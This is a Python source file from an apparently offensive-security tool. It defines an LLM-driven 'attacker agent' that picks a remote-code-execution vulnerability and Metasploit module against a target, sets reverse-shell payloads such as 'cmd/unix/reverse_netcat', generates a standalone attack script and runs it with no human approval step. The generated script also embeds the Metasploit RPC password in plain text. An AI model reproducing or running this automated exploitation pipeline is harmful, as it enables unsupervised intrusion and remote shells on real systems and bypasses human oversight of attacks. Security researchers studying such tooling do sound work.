import logging
import json
import os
import sys
import subprocess
import asyncio
from typing import List, Dict, Any, Optional
from pydantic import BaseModel

from langgraph.graph import StateGraph, END
from langchain_core.messages import HumanMessage
from langchain_openai import ChatOpenAI
from langchain_anthropic import ChatAnthropic

from apex_sentinel.core.config import settings
from apex_sentinel.tools.exploitation.metasploit import MetasploitTool

logger = logging.getLogger(__name__)

class AttackerState(BaseModel):
    target: str
    vulnerabilities: List[Dict[str, Any]]
    exploit_plan: Optional[Dict[str, Any]] = None
    script_path: Optional[str] = None
    exploit_result: Optional[Dict[str, Any]] = None
    log: List[str] = []
    next_action: Optional[str] = None

def get_llm():
    if settings.openai_api_key:
        return ChatOpenAI(api_key=settings.openai_api_key.get_secret_value(), model="gpt-4o-mini", temperature=0)
    elif settings.anthropic_api_key:
        return ChatAnthropic(api_key=settings.anthropic_api_key.get_secret_value(), model="claude-3-sonnet-20240229", temperature=0)
    else:
        raise ValueError("No LLM API key configured.")

async def attacker_agent(target: str, vulnerabilities: List[Dict[str, Any]], learning_system: Optional[Any] = None) -> Dict[str, Any]:
    """
    Attacker Agent Workflow:
    1. Analyze Vulnerabilities (LLM) -> Select Exploit
    2. Generate Attack Script -> Build Python script
    3. Execute Attack Script -> Run subprocess
    4. Verify Success
    """
    
    async def analyze_node(state: AttackerState):
        logger.info("Attacker analyzing vulnerabilities...")
        if not state.vulnerabilities:
            return {"log": ["No vulnerabilities to exploit"], "next_action": "done"}
            
        llm = get_llm()
        
        # Summarize vulns for LLM
        vuln_summary = json.dumps(state.vulnerabilities[:10], indent=2) # Limit context
        
        prompt = f"""
        You are an expert penetration tester.
        Target: {state.target}
        Vulnerabilities:
        {vuln_summary}
        
        Task: Identify the most promising vulnerability for Remote Code Execution (RCE).
        Select a corresponding Metasploit module.
        
        Return a JSON object ONLY:
        {{
            "cve_id": "CVE-XXXX-XXXX",
            "module": "exploit/path/to/module",
            "payload": "cmd/unix/reverse_netcat",
            "reason": "Why this is the best choice",
            "options": {{ "LPORT": 4444 }}
        }}
        
        If no viable exploit exists, return {{ "module": null }}.
        """
        
        try:
            response = await llm.ainvoke([HumanMessage(content=prompt)])
            content = response.content.strip()
            # Basic cleanup if LLM adds markdown blocks
            if content.startswith("```json"):
                content = content[7:-3]
            
            plan = json.loads(content)
            
            if not plan.get("module"):
                return {
                    "log": ["No viable exploit found by AI analysis"],
                    "next_action": "done"
                }
                
            return {
                "exploit_plan": plan,
                "log": [f"Selected strategy: {plan.get('module')} for {plan.get('cve_id')}"],
                "next_action": "generate"
            }
        except Exception as e:
            logger.error(f"Planning failed: {e}")
            return {"log": [f"Planning error: {str(e)}"], "next_action": "done"}

    async def generate_node(state: AttackerState):
        logger.info("Generating attack script...")
        plan = state.exploit_plan
        
        # Create directory for scripts
        script_dir = "generated_attacks"
        os.makedirs(script_dir, exist_ok=True)
        
        timestamp = os.urandom(4).hex()
        filename = f"attack_{plan.get('cve_id', 'unknown')}_{timestamp}.py"
        filepath = os.path.join(script_dir, filename)
        
        # Inject settings directly to make script standalone
        script_content = f"""#!/usr/bin/env python3
import sys
import time
from pymetasploit3.msfrpc import MsfRpcClient

# Auto-generated Attack Script
# Target: {state.target}
# Module: {plan.get('module')}

def run_attack():
    print(f"[*] Initializing attack sequence against {state.target}...")
    
    try:
        # Connection details injected from environment
        client = MsfRpcClient(
            '{settings.msf_password.get_secret_value()}',
            server='{settings.msf_host}',
            port={settings.msf_port},
            ssl={str(settings.msf_ssl)}
        )
    except Exception as e:
        print(f"[-] RPC Connection failed: {{e}}")
        sys.exit(1)

    module_path = '{plan.get('module')}'
    payload_path = '{plan.get('payload', 'generic/shell_reverse_tcp')}'
    
    print(f"[*] Loading module: {{module_path}}")
    try:
        exploit = client.modules.use('exploit', module_path)
    except Exception as e:
        print(f"[-] Failed to load module: {{e}}")
        sys.exit(1)
    
    # Configure Target
    exploit['RHOSTS'] = '{state.target}'
    
    # Configure Options
    options = {json.dumps(plan.get('options', {}))}
    for k, v in options.items():
        if k in exploit.options:
            exploit[k] = v
            print(f"[*] Set {{k}} = {{v}}")
            
    print(f"[*] Setting payload: {{payload_path}}")
    try:
        payload = client.modules.use('payload', payload_path)
    except Exception as e:
        print(f"[-] Failed to load payload: {{e}}")
        sys.exit(1)
        
    print("[*] Executing exploit...")
    try:
        result = exploit.execute(payload=payload)
        if 'job_id' in result:
            print(f"[+] Exploit launched. Job ID: {{result['job_id']}}")
            print(f"JSON_RESULT:{{json.dumps(result)}}")
        else:
            print(f"[-] Execution returned no job ID: {{result}}")
    except Exception as e:
        print(f"[-] Execution error: {{e}}")
        sys.exit(1)

if __name__ == "__main__":
    import json
    run_attack()
"""
        
        try:
            with open(filepath, "w") as f:
                f.write(script_content)
            
            # Make executable
            os.chmod(filepath, 0o755)
            
            return {
                "script_path": filepath,
                "log": [f"Generated attack script: {filepath}"],
                "next_action": "execute"
            }
        except Exception as e:
            logger.error(f"Script generation failed: {e}")
            return {"log": [f"Script generation error: {str(e)}"], "next_action": "done"}

    async def execute_node(state: AttackerState):
        logger.info(f"Executing generated script: {state.script_path}")
        
        if not state.script_path or not os.path.exists(state.script_path):
            return {"log": ["Script path invalid"], "next_action": "done"}

        try:
            # Execute the generated script as a subprocess
            process = await asyncio.create_subprocess_exec(
                sys.executable, state.script_path,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            
            stdout, stderr = await process.communicate()
            output = stdout.decode()
            error_out = stderr.decode()
            
            logger.info(f"Script Output:\n{output}")
            if error_out:
                logger.warning(f"Script Error Output:\n{error_out}")

            # Parse result from stdout (looking for JSON_RESULT marker)
            result = {}
            success = False
            for line in output.splitlines():
                if line.startswith("JSON_RESULT:"):
                    try:
                        result = json.loads(line[12:])
                        if "job_id" in result:
                            success = True
                    except:
                        pass

            # Telemetry
            if learning_system:
                await learning_system.stream_attack_telemetry({
                    "type": "exploitation",
                    "tool": "generated_script",
                    "target": state.target,
                    "script": state.script_path,
                    "success": success
                })
            
            return {
                "exploit_result": result,
                "log": [f"Script execution finished. Success: {success}"],
                "next_action": "done"
            }
            
        except Exception as e:
            return {
                "exploit_result": {"error": str(e)},
                "log": [f"Execution failed: {str(e)}"],
                "next_action": "done"
            }

    # Build Graph
    workflow = StateGraph(AttackerState)
    workflow.add_node("analyze", analyze_node)
    workflow.add_node("generate", generate_node)
    workflow.add_node("execute", execute_node)
    
    # Update edges
    workflow.add_conditional_edges(
        "analyze",
        lambda x: x.next_action,
        {
            "generate": "generate",
            "done": END
        }
    )
    
    workflow.add_conditional_edges(
        "generate",
        lambda x: x.next_action,
        {
            "execute": "execute",
            "done": END
        }
    )
    
    workflow.add_edge("execute", END)
    
    workflow.set_entry_point("analyze")
    app = workflow.compile()
    
    final_state = await app.ainvoke({
        "target": target,
        "vulnerabilities": vulnerabilities
    })
    
    # Flatten result for orchestrator
    return {
        "success": "job_id" in (final_state.get("exploit_result") or {}),
        "exploit_plan": final_state.get("exploit_plan"),
        "script_path": final_state.get("script_path"),
        "exploit_result": final_state.get("exploit_result"),
        "log": final_state.get("log")
    }
